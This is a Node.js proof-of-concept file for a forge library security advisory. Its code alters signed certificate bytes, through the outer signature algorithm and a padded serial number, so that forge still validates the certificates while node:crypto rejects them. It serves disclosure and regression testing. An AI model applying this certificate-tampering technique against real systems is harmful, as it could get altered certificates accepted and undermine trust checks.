// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-4f24-j528-49r3
//
// @inanna-malick
//
// Regression tests: tests/unit/x509.js ("signed bytes").
//
// Run: node tests/pocs/ghsa-4f24-j528-49r3.js

'use strict';
const assert = require('node:assert');
const crypto = require('node:crypto');
const forge = require('../..');

function ownerSetup() {
  const mkKey = () => crypto.generateKeyPairSync('rsa', {
    modulusLength: 2048,
    publicKeyEncoding: {type: 'spki', format: 'pem'},
    privateKeyEncoding: {type: 'pkcs1', format: 'pem'}
  });
  const caK = mkKey(), leafK = mkKey();
  const signCert = (serial, cn, pubPem, isCa) => {
    const c = forge.pki.createCertificate();
    c.publicKey = forge.pki.publicKeyFromPem(pubPem);
    c.serialNumber = serial;
    c.validity.notBefore = new Date('2025-01-01T00:00:00Z');
    c.validity.notAfter = new Date('2035-01-01T00:00:00Z');
    c.setSubject([{name: 'commonName', value: cn}]);
    c.setIssuer([{name: 'commonName', value: 'Test CA'}]);
    c.setExtensions([{name: 'basicConstraints', cA: isCa, critical: true}]);
    c.sign(forge.pki.privateKeyFromPem(caK.privateKey), forge.md.sha256.create());
    return forge.pki.certificateToPem(c);
  };
  return {
    caPem: signCert('01', 'Test CA', caK.publicKey, true),
    leafPem: signCert('05', 'leaf.example.com', leafK.publicKey, false)
  };
}

function externalActor(pub) {
  const asn1 = forge.asn1, pki = forge.pki;
  const store = pki.createCaStore([pub.caPem]);
  const caX509 = new crypto.X509Certificate(pub.caPem);
  const checkBoth = pem => {
    const forgeCert = pki.certificateFromPem(pem);
    const forgeOk = pki.verifyCertificateChain(store, [forgeCert]) === true;
    let nodeOk = false;
    try {
      nodeOk = new crypto.X509Certificate(pem).verify(caX509.publicKey);
    } catch(e) {
      nodeOk = false;
    }
    return {forgeOk, nodeOk, serial: forgeCert.serialNumber};
  };

  const ctrl = checkBoth(pub.leafPem);
  assert.strictEqual(ctrl.forgeOk, true);
  assert.strictEqual(ctrl.nodeOk, true);
  console.log('[control] unmodified leaf -> forge=' + ctrl.forgeOk +
    ' node:crypto=' + ctrl.nodeOk + ' serial=' + ctrl.serial);

  const tree1 = asn1.fromDer(forge.pem.decode(pub.leafPem)[0].body);
  tree1.value[1].value[1] = asn1.create(
    asn1.Class.UNIVERSAL, asn1.Type.OCTETSTRING, false, 'outer-param');
  const pem1 = forge.pem.encode({
    type: 'CERTIFICATE',
    body: asn1.toDer(tree1).getBytes()
  });
  const wit1 = checkBoth(pem1);
  assert.strictEqual(wit1.forgeOk, true);
  assert.strictEqual(wit1.nodeOk, false);
  console.log('[witness-1] zero-key outer signatureAlgorithm mutation -> forge=' +
    wit1.forgeOk + ' node:crypto=' + wit1.nodeOk);

  const tree2 = asn1.fromDer(forge.pem.decode(pub.leafPem)[0].body);
  const tbsDer = asn1.toDer(tree2.value[0]).getBytes();
  const algDer = asn1.toDer(tree2.value[1]).getBytes();
  const sigDer = asn1.toDer(tree2.value[2]).getBytes();
  const hdr = (tbsDer.charCodeAt(1) & 0x80) ? (2 + (tbsDer.charCodeAt(1) & 0x7f)) : 2;
  const body = tbsDer.slice(hdr).replace('\x02\x01\x05', '\x02\x02\x00\x05');
  const wrap = s => '\x30\x82' + String.fromCharCode(s.length >> 8, s.length & 0xff) + s;
  const pem2 = forge.pem.encode({
    type: 'CERTIFICATE',
    body: wrap(wrap(body) + algDer + sigDer)
  });
  const wit2 = checkBoth(pem2);
  assert.strictEqual(wit2.forgeOk, true);
  assert.strictEqual(wit2.nodeOk, false);
  assert.strictEqual(wit2.serial, '0005');
  console.log('[witness-2] zero-key TBS serial padding -> forge=' + wit2.forgeOk +
    ' node:crypto=' + wit2.nodeOk + ' serial=' + wit2.serial);
}

externalActor(ownerSetup());
